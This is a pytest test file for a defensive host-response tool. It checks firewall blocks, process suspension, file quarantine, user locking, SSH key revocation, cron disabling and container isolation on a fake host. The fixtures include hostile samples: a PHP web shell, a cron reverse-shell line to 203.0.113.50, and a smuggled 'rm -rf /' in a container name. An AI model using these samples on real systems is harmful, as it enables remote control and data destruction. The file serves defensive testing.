"""AIR-sec stage 3: the host arsenal (М3) and the signed command channel (М1 executor).

Host handlers run against a fake host root (temp dir, fake /proc, recorded argv instead of nft/usermod/docker,
recorded signals instead of kill). The broker path runs end to end: request → remote dry run → approval →
execute → rollback through the database transport and the executor API, with the executor in a thread.
"""
from __future__ import annotations

import io
import json
import logging
import os
import signal
import stat
import sys
import tarfile
import threading
import time
from datetime import UTC, datetime, timedelta
from types import SimpleNamespace

import pytest
from app.actions import catalog, hostsigning
from app.actions.catalog import ActionError, ExecContext
from app.actions.executors import host as host_actions
from app.models.actions import ActionRun
from app.models.hostsensor import HostCommand
from sqlalchemy import select
from tests.conftest import login, wait_for, wait_job

sys.path.insert(0, os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), 'sensor'))
from argus_sensor import arsenal, executor, signing  # noqa: E402

KEY = 'test-hostsensor-hmac-key-0123456789'
ADMIN = '10.0.0.1'
ATTACKER = '203.0.113.50'
PW = 'operator-password-long-123456'
posix_only = pytest.mark.skipif(sys.platform == 'win32', reason='fake /proc needs POSIX symlinks')


# ---------------------------------------------------------------- fake host


def write(path, text: str, mode: int | None = None) -> str:
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, 'w', encoding='utf-8', newline='\n') as fh:
        fh.write(text)
    if mode is not None:
        os.chmod(path, mode)
    return str(path)


def fake_proc(root, pid: int, name: str, *, ppid: int = 100, exe: str = '/usr/bin/sleep', cmdline: str = 'sleep 600', start: int = 4242):
    base = os.path.join(root, 'proc', str(pid))
    write(os.path.join(base, 'status'), f'Name:\t{name}\nPPid:\t{ppid}\nUid:\t33\t33\t33\t33\n')
    write(os.path.join(base, 'stat'), f'{pid} ({name}) S {ppid} ' + ' '.join(['0'] * 17) + f' {start} 0\n')
    with open(os.path.join(base, 'cmdline'), 'wb') as fh:
        fh.write(cmdline.replace(' ', '\0').encode() + b'\0')
    target = write(os.path.join(root, exe.lstrip('/')), '#!/bin/true\n')
    os.symlink(target, os.path.join(base, 'exe'))
    os.makedirs(os.path.join(base, 'fd'), exist_ok=True)
    os.symlink('/dev/null', os.path.join(base, 'fd', '0'))
    os.symlink(target, os.path.join(base, 'cwd'))


@pytest.fixture
def host(tmp_path):
    root = tmp_path / 'host'
    (root / 'proc').mkdir(parents=True)
    calls: list[list[str]] = []
    kills: list[tuple[int, int]] = []

    def runner(argv):
        calls.append(list(argv))
        if argv[:2] == ['nft', '--version']:
            return 0, 'nftables v1.0.6', ''
        if argv[:2] == ['docker', 'inspect']:
            return 0, json.dumps({'airsec_lab': {}, 'bridge': {}}), ''
        return 0, '', ''

    env = arsenal.HostEnv(root=str(root), proc_root=str(root / 'proc'), admin_ips={ADMIN}, runner=runner,
                          killer=lambda pid, sig: kills.append((pid, sig)))
    return SimpleNamespace(env=env, root=str(root), calls=calls, kills=kills)


def run(h, action, mode, params=None, rollback=None, cid='c1'):
    return arsenal.dispatch(h.env, action, mode, params or {}, rollback, cid)


# ---------------------------------------------------------------- firewall


def test_block_ip_dry_run_execute_rollback(host):
    dry = run(host, 'host.firewall.block_ip', 'dry_run', {'ip': ATTACKER, 'minutes': 60})
    assert dry['ok'] and 'would blocked' not in dry['summary'] and ATTACKER in dry['summary']
    assert not any(c[:3] == ['nft', 'add', 'element'] for c in host.calls)  # dry run changes nothing
    done = run(host, 'host.firewall.block_ip', 'execute', {'ip': ATTACKER, 'minutes': 60})
    assert done['ok'] and done['rollback_payload'] == {'ip': ATTACKER}
    assert ['nft', 'add', 'element', 'inet', 'airsec', 'blocklist', '{ 203.0.113.50 timeout 3600s }'] in host.calls
    assert any(c[:4] == ['nft', 'add', 'rule', 'inet'] and '@blocklist' in c for c in host.calls)
    back = run(host, 'host.firewall.block_ip', 'rollback', rollback=done['rollback_payload'])
    assert back['ok'] and host.calls[-1] == ['nft', 'delete', 'element', 'inet', 'airsec', 'blocklist', '{ 203.0.113.50 }']
    assert all(isinstance(c, list) and 'sh' not in c[:1] for c in host.calls)  # argv only, never a shell


def test_rate_limit_and_ipv6_sets(host):
    assert run(host, 'host.firewall.rate_limit_ip', 'execute', {'ip': ATTACKER, 'minutes': 30})['ok']
    assert host.calls[-1][5] == 'ratelimit' and 'timeout 1800s' in host.calls[-1][6]
    assert run(host, 'host.firewall.block_ip', 'execute', {'ip': '2001:db8::7', 'minutes': 5})['ok']
    assert host.calls[-1][5] == 'blocklist6'


@pytest.mark.parametrize('ip', [ADMIN, '127.0.0.1', '::1', '0.0.0.0', 'not-an-ip', '169.254.1.1'])  # noqa: S104
def test_block_refuses_admin_and_special_addresses(host, ip):
    out = run(host, 'host.firewall.block_ip', 'execute', {'ip': ip})
    assert not out['ok'] and out['details'].get('refused') and out['summary'].startswith('refused')
    assert not any(c[:3] == ['nft', 'add', 'element'] for c in host.calls)


# ---------------------------------------------------------------- processes


@posix_only
def test_suspend_saves_evidence_then_sigstop_and_rollback_sigcont(host):
    fake_proc(host.root, 4242, 'sleep')
    dry = run(host, 'host.process.suspend', 'dry_run', {'pid': 4242})
    assert dry['ok'] and not host.kills
    done = run(host, 'host.process.suspend', 'execute', {'pid': 4242}, cid='cmd-1')
    assert done['ok'] and host.kills == [(4242, signal.SIGSTOP)]
    evidence = json.load(open(done['details']['evidence'], encoding='utf-8'))
    assert evidence['process']['name'] == 'sleep' and evidence['exe_sha256'] and evidence['fds']
    assert stat.S_IMODE(os.stat(done['details']['evidence']).st_mode) == 0o600
    back = run(host, 'host.process.suspend', 'rollback', rollback=done['rollback_payload'])
    assert back['ok'] and host.kills[-1] == (4242, signal.SIGCONT)


@posix_only
def test_suspend_rollback_does_not_touch_a_reused_pid(host):
    fake_proc(host.root, 4242, 'sleep', start=111)
    back = run(host, 'host.process.suspend', 'rollback', rollback={'pid': 4242, 'start': 999})
    assert back['ok'] and 'reused' in back['summary'] and not host.kills


@posix_only
def test_suspend_of_an_exited_process_is_not_a_failure(host):
    out = run(host, 'host.process.suspend', 'execute', {'pid': 5555})
    assert out['ok'] and out['details']['already_exited'] and not host.kills


@posix_only
def test_process_guards_pid1_sshd_master_sensor_and_exe_mismatch(host):
    fake_proc(host.root, 77, 'sshd', ppid=1, exe='/usr/sbin/sshd', cmdline='sshd: /usr/sbin/sshd -D')
    fake_proc(host.root, 4242, 'sleep')
    for pid in (1, 0, 77, os.getpid()):
        out = run(host, 'host.process.kill', 'execute', {'pid': pid})
        assert not out['ok'] and out['details'].get('refused'), (pid, out)
    out = run(host, 'host.process.suspend', 'execute', {'pid': 4242, 'expect_exe': '/usr/bin/python3'})
    assert not out['ok'] and 'reused' in out['summary']
    assert not host.kills


@posix_only
def test_kill_is_irreversible(host):
    fake_proc(host.root, 4242, 'sleep')
    assert run(host, 'host.process.kill', 'execute', {'pid': 4242})['ok'] and host.kills == [(4242, signal.SIGKILL)]
    assert not run(host, 'host.process.kill', 'rollback', rollback={'pid': 4242})['ok']


# ---------------------------------------------------------------- files


def test_quarantine_moves_file_mode_000_journal_and_restore(host):
    path = write(os.path.join(host.root, 'var/www/html/uploads/shell.php'), '<?php system($_GET["c"]); ?>\n', 0o644)
    dry = run(host, 'host.file.quarantine', 'dry_run', {'path': '/var/www/html/uploads/shell.php'})
    assert dry['ok'] and os.path.exists(path)
    done = run(host, 'host.file.quarantine', 'execute', {'path': '/var/www/html/uploads/shell.php'}, cid='q1')
    assert done['ok'] and not os.path.exists(path)
    stored = done['details']['stored']
    if sys.platform != 'win32':
        assert stat.S_IMODE(os.stat(stored).st_mode) == 0
    journal = [json.loads(line) for line in open(host.env.state('quarantine', 'journal.jsonl'), encoding='utf-8')]
    assert journal[-1]['path'] == '/var/www/html/uploads/shell.php' and journal[-1]['sha256'] == done['details']['sha256']
    back = run(host, 'host.file.quarantine', 'rollback', rollback=done['rollback_payload'])
    assert back['ok'] and open(path, encoding='utf-8').read().startswith('<?php')


def test_quarantine_refuses_outside_paths_symlinks_and_changed_files(host):
    write(os.path.join(host.root, 'etc/passwd'), 'root:x:0:0::/root:/bin/bash\n')
    assert run(host, 'host.file.quarantine', 'execute', {'path': '/etc/passwd'})['details'].get('refused')
    assert run(host, 'host.file.quarantine', 'execute', {'path': '/var/www/../etc/passwd'})['details'].get('refused')
    assert run(host, 'host.file.quarantine', 'execute', {'path': 'var/www/x.php'})['details'].get('refused')
    shell = write(os.path.join(host.root, 'var/www/html/a.php'), 'x')
    out = run(host, 'host.file.quarantine', 'execute', {'path': '/var/www/html/a.php', 'sha256': '0' * 64})
    assert not out['ok'] and os.path.exists(shell)
    if sys.platform != 'win32':
        os.symlink(os.path.join(host.root, 'etc/passwd'), os.path.join(host.root, 'var/www/html/link.php'))
        assert run(host, 'host.file.quarantine', 'execute', {'path': '/var/www/html/link.php'})['details'].get('refused')


# ---------------------------------------------------------------- accounts, keys, cron


def test_user_lock_and_unlock_and_root_is_protected(host):
    write(os.path.join(host.root, 'etc/passwd'), 'root:x:0:0::/root:/bin/bash\nwww-data:x:33:33::/var/www:/usr/sbin/nologin\n')
    write(os.path.join(host.root, 'etc/shadow'), 'root:$y$abc:19000:0:99999:7:::\nwww-data:*:19000:0:99999:7:::\n')
    done = run(host, 'host.user.lock', 'execute', {'user': 'www-data'})
    assert done['ok'] and ['usermod', '-L', '-e', '1', 'www-data'] in host.calls and ['pkill', '-KILL', '-u', 'www-data'] in host.calls
    back = run(host, 'host.user.lock', 'rollback', rollback=done['rollback_payload'])
    assert back['ok'] and ['usermod', '-U', 'www-data'] in host.calls
    for user in ('root', 'nobody-here', '../etc'):
        assert run(host, 'host.user.lock', 'execute', {'user': user})['details'].get('refused'), user


KEY_A = 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl admin@laptop'
KEY_B = 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBEi7lqVdSKBsnBQbnoS4HptRgWS8chlR0GCZ6kNQXv8 attacker@kali'


def test_revoke_ssh_key_by_line_and_fingerprint_with_backup_and_restore(host):
    path = write(os.path.join(host.root, 'var/www/.ssh/authorized_keys'), f'{KEY_A}\n{KEY_B}\n')
    done = run(host, 'host.ssh.revoke_key', 'execute', {'path': '/var/www/.ssh/authorized_keys', 'key_line': KEY_B}, cid='k1')
    assert done['ok'] and open(path, encoding='utf-8').read() == KEY_A + '\n'
    assert open(done['details']['backup'], encoding='utf-8').read().count('ssh-ed25519') == 2
    back = run(host, 'host.ssh.revoke_key', 'rollback', rollback=done['rollback_payload'])
    assert back['ok'] and KEY_B in open(path, encoding='utf-8').read()
    fp = arsenal.ssh_fingerprint(KEY_B)
    assert fp.startswith('SHA256:')
    assert run(host, 'host.ssh.revoke_key', 'execute', {'path': '/var/www/.ssh/authorized_keys', 'fingerprint': fp}, cid='k2')['ok']
    assert KEY_B not in open(path, encoding='utf-8').read() and KEY_A in open(path, encoding='utf-8').read()
    write(os.path.join(host.root, 'var/www/.ssh/config'), 'Host *\n')
    assert run(host, 'host.ssh.revoke_key', 'execute', {'path': '/var/www/.ssh/config', 'key_line': 'Host *'})['details'].get('refused')


def test_disable_cron_entry_and_reenable(host):
    line = '* * * * * /bin/bash -c "bash -i >& /dev/tcp/203.0.113.50/4444 0>&1"'
    path = write(os.path.join(host.root, 'var/spool/cron/crontabs/www-data'), f'# m h dom mon dow command\n{line}\n')
    assert run(host, 'host.cron.disable_entry', 'dry_run', {'path': '/var/spool/cron/crontabs/www-data', 'line': line})['ok']
    done = run(host, 'host.cron.disable_entry', 'execute', {'path': '/var/spool/cron/crontabs/www-data', 'line': line}, cid='cr1')
    assert done['ok'] and f'#airsec-disabled {line}' in open(path, encoding='utf-8').read().splitlines()
    back = run(host, 'host.cron.disable_entry', 'rollback', rollback=done['rollback_payload'])
    assert back['ok'] and line in open(path, encoding='utf-8').read().splitlines()
    assert run(host, 'host.cron.disable_entry', 'execute', {'path': '/etc/shadow', 'line': line})['details'].get('refused')


def test_container_isolate_and_reconnect(host):
    done = run(host, 'host.container.isolate', 'execute', {'container': 'dvwa'})
    assert done['ok'] and ['docker', 'network', 'disconnect', '--force', 'airsec_lab', 'dvwa'] in host.calls
    back = run(host, 'host.container.isolate', 'rollback', rollback=done['rollback_payload'])
    assert back['ok'] and ['docker', 'network', 'connect', 'bridge', 'dvwa'] in host.calls
    assert run(host, 'host.container.isolate', 'execute', {'container': 'a;rm -rf /'})['details'].get('refused')


def test_forensics_snapshot_archive(host):
    write(os.path.join(host.root, 'var/www/html/index.php'), 'hello')
    write(os.path.join(host.root, 'var/log/auth.log'), 'Dec 10 sshd[1]: Failed password for root\n')
    done = run(host, 'host.forensics.snapshot', 'execute', {'reason': 'incident'}, cid='f1')
    assert done['ok']
    with tarfile.open(done['details']['archive'], 'r:gz') as tar:
        names = set(tar.getnames())
        hashes = json.load(io.TextIOWrapper(tar.extractfile('hashes.json'), encoding='utf-8'))
    assert {'processes.json', 'tcp.txt', 'auth.log.tail', 'hashes.json'} <= names
    assert '/var/www/html/index.php' in hashes
    assert run(host, 'host.forensics.snapshot', 'rollback', rollback=done['rollback_payload'])['ok']


def test_dispatch_rejects_unknown_actions_and_modes(host):
    assert not run(host, 'host.shell.exec', 'execute', {'cmd': 'id'})['ok']
    assert not run(host, 'host.firewall.block_ip', 'destroy', {'ip': ATTACKER})['ok']
    assert set(arsenal.CATALOG) == set(host_actions.HOST_ACTIONS)


# ---------------------------------------------------------------- signing and the executor's checks


def signed(**over) -> dict:
    now = datetime.now(UTC).replace(microsecond=0)
    cmd = {'id': 'cmd-1', 'host': 'target', 'action': 'host.firewall.block_ip', 'mode': 'execute', 'params': {'ip': ATTACKER, 'minutes': 60},
           'issued_at': now.isoformat(), 'expires_at': (now + timedelta(seconds=60)).isoformat(), 'nonce': os.urandom(8).hex()}
    cmd.update(over)
    cmd['signature'] = hostsigning.sign(cmd, KEY)
    return cmd


def test_server_and_sensor_sign_identically():
    cmd = signed()
    assert signing.sign(cmd, KEY) == hostsigning.sign(cmd, KEY) == cmd['signature']
    res = {'id': 'cmd-1', 'ok': True, 'summary': 'x', 'details': {'a': [1, 'é']}, 'rollback_payload': {'ip': ATTACKER}}
    assert signing.sign(res, KEY, signing.RESULT_FIELDS) == hostsigning.sign(res, KEY, hostsigning.RESULT_FIELDS)
    assert signing.COMMAND_FIELDS == hostsigning.COMMAND_FIELDS and signing.RESULT_FIELDS == hostsigning.RESULT_FIELDS


def test_executor_rejects_tampering_wrong_host_expiry_replay_and_unknown_actions(tmp_path):
    nonces = executor.NonceCache(str(tmp_path / 'nonces.json'))
    check = lambda c, **kw: executor.check_command(c, secret=KEY, host='target', nonces=nonces, **kw)  # noqa: E731
    good = signed()
    assert check(good) == ''
    assert check(good) == 'replayed nonce'
    assert executor.NonceCache(str(tmp_path / 'nonces.json')).add(good['nonce']) is False  # survives a restart
    tampered = signed()
    tampered['params'] = {'ip': ADMIN, 'minutes': 60}
    assert check(tampered) == 'bad signature'
    assert executor.check_command(signed(), secret='other-key', host='target', nonces=nonces) == 'bad signature'
    assert "not 'target'" in check(signed(host='other-host'))
    past = datetime.now(UTC) - timedelta(minutes=5)
    assert check(signed(issued_at=past.isoformat(), expires_at=(past + timedelta(seconds=60)).isoformat())) == 'command expired'
    future = datetime.now(UTC) + timedelta(minutes=5)
    assert 'future' in check(signed(issued_at=future.isoformat(), expires_at=(future + timedelta(seconds=60)).isoformat()))
    now = datetime.now(UTC)
    assert check(signed(issued_at=now.isoformat(), expires_at=(now + timedelta(hours=1)).isoformat())) == 'command lifetime too long'
    assert 'not in the host catalog' in check(signed(action='host.shell.exec'))
    assert check(signed(nonce='')) == 'replayed nonce'
    assert executor.check_command(signed(), secret='', host='target', nonces=nonces) == 'executor has no HMAC key configured'


def test_run_command_returns_a_signed_result_and_never_runs_rejected_commands(host, tmp_path):
    nonces = executor.NonceCache()
    body = executor.run_command(host.env, signed(), secret=KEY, host='target', nonces=nonces)
    assert body['ok'] and hostsigning.verify(body, body['signature'], KEY, hostsigning.RESULT_FIELDS)
    host.calls.clear()
    bad = signed()
    bad['signature'] = '0' * 64
    body = executor.run_command(host.env, bad, secret=KEY, host='target', nonces=nonces)
    assert not body['ok'] and body['details']['rejected'] and not host.calls


# ---------------------------------------------------------------- server-side catalog and guards


def test_catalog_risk_tiers_follow_the_spec(settings, monkeypatch):
    risks = {name: (catalog.get(name).risk, catalog.get(name).reversible) for name in host_actions.HOST_ACTIONS}
    assert risks['host.firewall.block_ip'] == ('medium', True)
    assert risks['host.firewall.rate_limit_ip'] == ('low', True)
    assert risks['host.process.suspend'] == ('medium', True)
    assert risks['host.process.kill'] == ('high', False)
    assert risks['host.forensics.snapshot'] == ('low', True)
    assert all(r == ('medium', True) for n, r in risks.items() if n in (
        'host.file.quarantine', 'host.user.lock', 'host.ssh.revoke_key', 'host.cron.disable_entry', 'host.container.isolate'))
    monkeypatch.delenv('ACTIONS_HOSTSENSOR_HMAC_KEY', raising=False)
    assert not catalog.get('host.firewall.block_ip').available(settings)
    monkeypatch.setenv('ACTIONS_HOSTSENSOR_HMAC_KEY', KEY)
    assert catalog.get('host.firewall.block_ip').available(settings)
    assert catalog.get('host.process.suspend').validate({'host': 'target', 'pid': 1})  # schema minimum 2


async def _noop():
    return None


@pytest.mark.asyncio
async def test_server_guards_refuse_before_anything_is_queued(settings):
    settings.sentinel_admin_ips = ADMIN
    sent = []

    async def transport(ctx, h, action, mode, params):
        sent.append((action, mode, params))
        return {'ok': True, 'summary': 'ok'}

    host_actions.set_transport(transport)
    try:
        ctx = ExecContext(tenant_id='t', settings=settings, request=SimpleNamespace(id='r1'), logger=logging.getLogger('t'), heartbeat=_noop)
        cases = [('host.firewall.block_ip', {'host': 'target', 'ip': ADMIN}), ('host.firewall.block_ip', {'host': 'target', 'ip': '127.0.0.1'}),
                 ('host.file.quarantine', {'host': 'target', 'path': '/etc/shadow'}),
                 ('host.file.quarantine', {'host': 'target', 'path': '/var/www/../etc/shadow'}),
                 ('host.user.lock', {'host': 'target', 'user': 'root'}),
                 ('host.ssh.revoke_key', {'host': 'target', 'path': '/root/.ssh/config', 'key_line': 'x'}),
                 ('host.cron.disable_entry', {'host': 'target', 'path': '/etc/passwd', 'line': '* * * * * x'})]
        for name, params in cases:
            action = catalog.get(name)
            with pytest.raises(ActionError, match='refused'):
                await action.execute(action.normalize(params), ctx)
        assert sent == []
        ok = await catalog.get('host.firewall.block_ip').dry_run({'host': 'target', 'ip': ATTACKER, 'minutes': 60}, ctx)
        assert ok.ok and ok.blast_radius['ids'] == [f'target:{ATTACKER}'] and sent[-1][1] == 'dry_run'
        assert sent[-1][2] == {'ip': ATTACKER, 'minutes': 60}  # the host never receives the 'host' routing field
    finally:
        host_actions.set_transport(None)


# ---------------------------------------------------------------- end to end through the API


class ExecutorThread(threading.Thread):
    """The sensor's executor loop against the in-process API (one TestClient of its own)."""

    def __init__(self, app, key: str, env: arsenal.HostEnv, host: str = 'target', secret: str = KEY):
        super().__init__(daemon=True)
        from fastapi.testclient import TestClient

        self.client, self.key, self.env, self.host, self.secret = TestClient(app), key, env, host, secret
        self.nonces = executor.NonceCache()
        self.stop = threading.Event()
        self.handled: list[dict] = []

    def run(self):
        while not self.stop.is_set():
            r = self.client.get('/api/v1/hostsensor/commands', params={'host': self.host, 'wait': 1}, headers={'X-API-Key': self.key})
            if r.status_code != 200:
                time.sleep(0.1)
                continue
            for cmd in r.json()['items']:
                body = executor.run_command(self.env, cmd, secret=self.secret, host=self.host, nonces=self.nonces)
                self.handled.append({'cmd': cmd, 'result': body})
                self.client.post(f'/api/v1/hostsensor/commands/{cmd["id"]}/result', json=body, headers={'X-API-Key': self.key})


@pytest.fixture
def executor_thread(app, owner, ingest_key, host, monkeypatch):
    monkeypatch.setenv('ACTIONS_HOSTSENSOR_HMAC_KEY', KEY)
    worker = ExecutorThread(app, ingest_key, host.env)
    worker.start()
    yield worker
    worker.stop.set()
    worker.join(timeout=5)


def _enable_actions(client, headers):
    assert client.post('/api/v1/actions/kill-switch', json={'enabled': False, 'reason': 'tests'}, headers=headers).status_code == 200


def test_block_ip_end_to_end_request_approve_execute_rollback(app, owner, make_user, executor_thread, host, db):
    from fastapi.testclient import TestClient

    client, headers = owner
    _enable_actions(client, headers)
    make_user('op1@test.local', PW, 'operator')
    op = TestClient(app)
    oh = login(op, 'op1@test.local', PW)
    r = op.post('/api/v1/actions/requests', headers=oh, json={'action_type': 'host.firewall.block_ip', 'reason': 'brute force',
                                                              'params': {'host': 'target', 'ip': ATTACKER, 'minutes': 60}})
    assert r.status_code == 201, r.text
    req = r.json()
    assert req['dry_run']['ok'] is True and ATTACKER in req['dry_run']['summary'], req['dry_run']
    rid = req['id']
    assert client.post(f'/api/v1/actions/requests/{rid}/approve', json={'decision': 'approve'}, headers=headers).json()['status'] == 'approved'
    accepted = client.post(f'/api/v1/actions/requests/{rid}/execute', headers=headers)
    assert accepted.status_code == 202, accepted.text
    job = wait_job(client, headers, accepted.json()['job_id'], timeout=40)
    assert job['status'] == 'completed', job
    detail = client.get(f'/api/v1/actions/requests/{rid}', headers=headers).json()
    assert detail['status'] == 'executed', detail
    assert ['nft', 'add', 'element', 'inet', 'airsec', 'blocklist', '{ 203.0.113.50 timeout 3600s }'] in host.calls
    modes = [h['cmd']['mode'] for h in executor_thread.handled]
    assert modes == ['dry_run', 'dry_run', 'execute']  # request-time plan, pre-execution plan, execution
    run_id = detail['runs'][0]['id']
    rb = client.post(f'/api/v1/actions/runs/{run_id}/rollback', headers=headers)
    assert rb.status_code == 202 and wait_job(client, headers, rb.json()['job_id'], timeout=40)['status'] == 'completed'
    assert client.get(f'/api/v1/actions/runs/{run_id}', headers=headers).json()['status'] == 'rolled_back'
    assert host.calls[-1] == ['nft', 'delete', 'element', 'inet', 'airsec', 'blocklist', '{ 203.0.113.50 }']
    rows = db.execute(select(HostCommand).order_by(HostCommand.issued_at)).scalars().all()
    # the request-time dry run runs before Argus assigns the request id; every later command is linked to it
    assert [r.status for r in rows] == ['succeeded'] * 4 and [r.action_request_id for r in rows] == ['', rid, rid, rid]
    history = client.get('/api/v1/hostsensor/history', headers=headers).json()['items']
    assert len(history) == 4 and history[0]['mode'] == 'rollback'


def test_executor_offline_means_failed_dry_run_and_expired_command(app, owner, make_user, monkeypatch, db):
    from fastapi.testclient import TestClient

    monkeypatch.setenv('ACTIONS_HOSTSENSOR_HMAC_KEY', KEY)
    app.state.settings.hostsensor_command_timeout_seconds = 2
    client, headers = owner
    _enable_actions(client, headers)
    make_user('op1@test.local', PW, 'operator')
    op = TestClient(app)
    oh = login(op, 'op1@test.local', PW)
    r = op.post('/api/v1/actions/requests', headers=oh, json={'action_type': 'host.firewall.block_ip', 'reason': 'x',
                                                              'params': {'host': 'ghost', 'ip': ATTACKER}})
    assert r.status_code == 201, r.text
    assert r.json()['dry_run']['ok'] is False and 'did not answer' in r.json()['dry_run']['summary']
    assert [c.status for c in db.execute(select(HostCommand)).scalars().all()] == ['expired']


def test_command_api_requires_the_sensor_key_and_a_valid_result_signature(app, owner, ingest_key, monkeypatch):
    client, headers = owner
    monkeypatch.setenv('ACTIONS_HOSTSENSOR_HMAC_KEY', KEY)
    assert client.get('/api/v1/hostsensor/commands', params={'host': 'target'}).status_code in (401, 403)
    assert client.get('/api/v1/hostsensor/commands', params={'host': 'target'}, headers=headers).status_code == 401  # session, not a key
    with app.state.db_factory() as s:
        cmd = host_actions.build_command(SimpleNamespace(tenant_id=app.state.default_tenant_id, request_id='r'), 'target',
                                         'host.firewall.block_ip', 'execute', {'ip': ATTACKER, 'minutes': 60}, KEY, 60)
        s.add(cmd)
        s.commit()
        cid = cmd.id
    items = client.get('/api/v1/hostsensor/commands', params={'host': 'target'}, headers={'X-API-Key': ingest_key}).json()['items']
    assert [i['id'] for i in items] == [cid] and hostsigning.verify(items[0], items[0]['signature'], KEY)
    assert client.get('/api/v1/hostsensor/commands', params={'host': 'target'}, headers={'X-API-Key': ingest_key}).json()['items'] == []
    forged = {'id': cid, 'ok': True, 'summary': 'done', 'details': {}, 'rollback_payload': None, 'signature': '0' * 64}
    assert client.post(f'/api/v1/hostsensor/commands/{cid}/result', json=forged, headers={'X-API-Key': ingest_key}).status_code == 400
    good = dict(forged)
    good['signature'] = hostsigning.sign(good, KEY, hostsigning.RESULT_FIELDS)
    r = client.post(f'/api/v1/hostsensor/commands/{cid}/result', json=good, headers={'X-API-Key': ingest_key})
    assert r.status_code == 200 and r.json()['status'] == 'succeeded'


# ---------------------------------------------------------------- autonomous response from Sentinel detections


@pytest.fixture
def direct_host(host, monkeypatch):
    """Skip the database round trip: the broker's host calls go straight to the arsenal on the fake host."""
    monkeypatch.setenv('ACTIONS_HOSTSENSOR_HMAC_KEY', KEY)
    seen = []

    async def transport(ctx, h, action, mode, params):
        seen.append((action, mode, dict(params)))
        if mode == 'rollback':
            return arsenal.dispatch(host.env, action, mode, {}, params, 'direct')
        return arsenal.dispatch(host.env, action, mode, params, None, 'direct')

    host_actions.set_transport(transport)
    yield SimpleNamespace(seen=seen, host=host)
    host_actions.set_transport(None)


def test_install_playbooks_and_brute_force_is_blocked_autonomously(app, owner, ingest_key, direct_host, db):
    client, headers = owner
    app.state.settings.autoresponse_enabled = True
    _enable_actions(client, headers)
    r = client.post('/api/v1/hostsensor/playbooks/install', json={'mode': 'enforce'}, headers=headers)
    assert r.status_code == 200, r.text
    assert len(r.json()['items']) == len(__import__('app.api.hostsensor', fromlist=['x']).DEFAULT_PLAYBOOKS)
    assert client.post('/api/v1/hostsensor/playbooks/install', json={'mode': 'enforce'}, headers=headers).status_code == 200  # idempotent
    assert len(client.get('/api/v1/autoresponse/playbooks?limit=100', headers=headers).json()['items']) == 10
    now = datetime.now(UTC)
    events = [{'id': f'b{i}', 'ts': (now + timedelta(milliseconds=200 * i)).isoformat(), 'action': 'auth.ssh.login.failed', 'actor': ATTACKER,
               'entity': 'target', 'host': 'target', 'title': 'ssh failed',
               'fields': {'src_ip': ATTACKER, 'user': 'root', 'method': 'password', 'host': 'target'}} for i in range(12)]
    started = time.perf_counter()
    resp = client.post('/api/v1/ingest/hostsensor', json={'sensor': {'host': 'target'}, 'events': events}, headers={'X-API-Key': ingest_key})
    assert resp.status_code == 200, resp.text
    wait_for(lambda: any(a == 'host.firewall.block_ip' and m == 'execute' for a, m, _ in direct_host.seen), timeout=20)
    elapsed = time.perf_counter() - started
    assert elapsed < 5, elapsed  # ТЗ: event → level-1 action ≤ 5 s
    executed = [p for a, m, p in direct_host.seen if m == 'execute']
    assert executed == [{'ip': ATTACKER, 'minutes': 60}]
    assert ['nft', 'add', 'element', 'inet', 'airsec', 'blocklist', '{ 203.0.113.50 timeout 3600s }'] in direct_host.host.calls

    def _run_done():
        db.expire_all()
        return db.execute(select(ActionRun).where(ActionRun.status == 'executed')).scalars().all()

    wait_for(_run_done, timeout=10)
